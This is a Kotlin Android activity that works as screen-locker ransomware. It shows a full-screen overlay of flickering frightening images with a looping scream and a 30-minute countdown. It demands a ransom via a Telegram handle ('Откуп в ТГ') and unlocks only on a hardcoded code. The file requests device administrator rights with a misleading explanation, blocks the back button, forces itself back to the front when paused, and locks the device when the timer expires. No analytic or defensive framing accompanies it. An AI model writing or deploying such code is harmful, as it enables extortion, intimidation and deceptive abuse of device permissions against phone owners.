package com.example.myapp

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Color
import android.media.MediaPlayer
import android.os.Bundle
import android.os.CountDownTimer
import android.os.Handler
import android.os.Looper
import android.view.Gravity
import android.view.KeyEvent
import android.view.WindowManager
import android.widget.EditText
import android.widget.FrameLayout
import android.widget.ImageView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import kotlin.random.Random

class MainActivity : AppCompatActivity() {

    private lateinit var imageView: ImageView
    private lateinit var timerText: TextView
    private lateinit var codeBox: EditText
    private lateinit var overlay: FrameLayout
    private lateinit var mediaPlayer: MediaPlayer

    private val handler = Handler(Looper.getMainLooper())
    private val scenes = intArrayOf(
        R.raw.scene_red,
        R.raw.scene_bw,
        R.raw.scene_eyes,
        R.raw.scene_close
    )

    private var remainingSeconds = 30 * 60
    private var unlocked = false

    private val countdown = object : CountDownTimer(30 * 60 * 1000L, 1000L) {
        override fun onTick(millisUntilFinished: Long) {
            remainingSeconds = (millisUntilFinished / 1000).toInt()
            val m = remainingSeconds / 60
            val s = remainingSeconds % 60
            timerText.text = String.format("%02d:%02d", m, s)
        }

        override fun onFinish() {
            if (!unlocked) {
                lockScreen()
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        supportActionBar?.hide()

        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        window.setFlags(
            WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
            WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
        )

        overlay = FrameLayout(this)
        overlay.setBackgroundColor(Color.BLACK)

        imageView = ImageView(this)
        imageView.scaleType = ImageView.ScaleType.CENTER_CROP
        overlay.addView(imageView, FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.MATCH_PARENT,
            FrameLayout.LayoutParams.MATCH_PARENT
        ))

        timerText = TextView(this)
        timerText.textSize = 64f
        timerText.setTextColor(Color.RED)
        timerText.text = "30:00"
        val timerParams = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.WRAP_CONTENT,
            FrameLayout.LayoutParams.WRAP_CONTENT
        )
        timerParams.leftMargin = 100
        timerParams.topMargin = 100
        overlay.addView(timerText, timerParams)

        codeBox = EditText(this)
        codeBox.hint = "Введи код"
        codeBox.setTextColor(Color.WHITE)
        codeBox.setHintTextColor(Color.GRAY)
        codeBox.setBackgroundColor(Color.DKGRAY)
        codeBox.textSize = 24f
        codeBox.setOnKeyListener { _, keyCode, event ->
            if (event.action == KeyEvent.ACTION_DOWN && keyCode == KeyEvent.KEYCODE_ENTER) {
                if (codeBox.text.toString().trim() == "P7xK9mQ2") {
                    unlocked = true
                    countdown.cancel()
                    mediaPlayer.stop()
                    finish()
                } else {
                    codeBox.setText("")
                }
                true
            } else false
        }
        val codeParams = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.MATCH_PARENT,
            FrameLayout.LayoutParams.WRAP_CONTENT
        )
        codeParams.leftMargin = 80
        codeParams.rightMargin = 80
        codeParams.bottomMargin = 120
        codeParams.gravity = Gravity.BOTTOM
        overlay.addView(codeBox, codeParams)

        val tgText = TextView(this)
        tgText.text = "Откуп в ТГ: Tupowwat"
        tgText.textSize = 32f
        tgText.setTextColor(Color.YELLOW)
        tgText.gravity = Gravity.CENTER
        val tgParams = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.MATCH_PARENT,
            FrameLayout.LayoutParams.WRAP_CONTENT
        )
        tgParams.bottomMargin = 40
        tgParams.gravity = Gravity.BOTTOM
        overlay.addView(tgText, tgParams)

        setContentView(overlay)

        mediaPlayer = MediaPlayer.create(this, R.raw.scream)
        mediaPlayer.isLooping = true
        mediaPlayer.start()

        countdown.start()
        startFlicker()

        requestDeviceAdmin()
    }

    private fun startFlicker() {
        val runnable = object : Runnable {
            override fun run() {
                if (unlocked) return
                val idx = Random.nextInt(scenes.size)
                imageView.setImageResource(scenes[idx])
                handler.postDelayed(this, 120)
            }
        }
        handler.post(runnable)
    }

    private fun requestDeviceAdmin() {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(this, MyDeviceAdminReceiver::class.java)
        if (!dpm.isAdminActive(admin)) {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
            intent.putExtra(
                DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "Для блокировки экрана по таймеру"
            )
            startActivity(intent)
        }
    }

    private fun lockScreen() {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(this, MyDeviceAdminReceiver::class.java)
        if (dpm.isAdminActive(admin)) {
            dpm.lockNow()
        }
        mediaPlayer.stop()
    }

    override fun onBackPressed() {
    }

    override fun onPause() {
        super.onPause()
        if (!unlocked) {
            val intent = Intent(this, MainActivity::class.java)
            intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            startActivity(intent)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        countdown.cancel()
        handler.removeCallbacksAndMessages(null)
        if (::mediaPlayer.isInitialized) {
            mediaPlayer.release()
        }
    }
}
